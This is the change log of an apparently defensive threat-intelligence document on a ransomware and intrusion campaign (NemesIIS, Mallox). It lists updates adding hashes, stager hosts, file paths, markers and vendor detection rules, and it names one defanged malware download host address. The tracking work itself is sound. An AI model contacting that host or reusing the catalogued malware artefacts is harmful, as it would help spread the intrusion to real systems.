| 2026-12-10 22:24 | Added Huntress update 6 victim count, CISA ransomware flag and Microsoft exploited status, plus Bitdefender winhost.exe path and MARKEROK and ARTEX-P5- markers [H], [TD], [BD] |
| 2026-12-10 20:25 | Confirmed script download host 45.86.68[.]64 with a further source [BP] |
| 2026-12-10 18:24 | Added Akamai configuration control (target framework 4.6.2 or higher) to the rules table [AK] |
| 2026-12-10 17:50 | Added Huntress update 5 counts, FE exploit sources and chunked upload, SYM stager hosts, hashes and host artefacts, BD nvm.exe hash and stager ports, TD loader hash, P source addresses, KB list, and rules from Akamai, Corelight, Qualys, Previdian [H], [FE], [SYM], [BD], [TD], [P], [BP], [Q], [AK] |
| 2026-12-10 17:39 | Added section 9.1 with published detection and mitigation rules [BD], [H], [TD], [TS]; documented the automated source check |
| 2026-12-10 16:59 | Added Symantec indicators for the NemesIIS-End and NemesIIS-VBS activity (c2py implant, loaders, hosts, three hashes, scanning sources) and the Mallox SHA-256 from the Bitdefender file; attributions checked against the sources [SYM], [BD], [FE], [H] |
| 2026-12-10 16:41 | Added Huntress update 4 indicators (14 hashes, hosting addresses, files, persistence, victim count) and further Bitdefender hosts and file names; confirmed existing hosts [H], [BD] |
| 2026-12-10 16:22 | Document renamed to a stable file name, licence added, change log introduced |
| 2026-12-10 16:00 | Initial version |
